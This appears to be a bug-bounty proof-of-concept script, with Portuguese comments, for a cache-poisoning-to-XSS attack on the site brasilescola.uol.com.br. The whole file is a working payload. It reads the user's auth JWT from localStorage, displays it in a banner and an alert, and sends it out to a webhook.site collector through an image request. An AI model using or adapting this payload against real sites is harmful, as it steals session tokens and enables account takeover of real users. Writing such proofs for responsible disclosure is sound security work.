/* PoC - cache poisoning XFH -> XSS (brasilescola.uol.com.br)
   Executado como modulo cross-origin a partir do host envenenado.
   1) banner visivel com o JWT lido do localStorage
   2) alert() com o token (prova interativa)
   3) envia o token ao coletor (webhook.site) */
(function () {
  var token = '';
  try {
    token = localStorage.getItem('persist:brasilescola.auth.token') || '';
  } catch (e) {
    token = 'ERR:' + e.name;
  }

  // 1) prova visual na propria pagina
  var box = document.createElement('div');
  box.id = 'xss-poc-banner';
  box.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#b00020;color:#fff;font:14px/1.4 monospace;padding:12px;text-align:center;box-shadow:0 2px 8px rgba(0,0,0,.4)';
  box.textContent = 'XSS executado em ' + location.origin + ' | token (' + token.length + ' chars): ' + token.slice(0, 40) + '...';
  (document.body || document.documentElement).appendChild(box);

  // 2) alert com o token (visivel para o triager)
  setTimeout(function () {
    alert('XSS em ' + location.origin + '\n\nJWT (' + token.length + ' chars):\n' + token);
  }, 300);

  // 3) exfiltracao para o webhook.site
  var img = new Image();
  img.src = 'https://webhook.site/e20543b7-33af-44e4-8180-683ae1e85cd2?token=' +
    encodeURIComponent(token) +
    '&origin=' + encodeURIComponent(location.origin) +
    '&r=' + Math.random();
})();
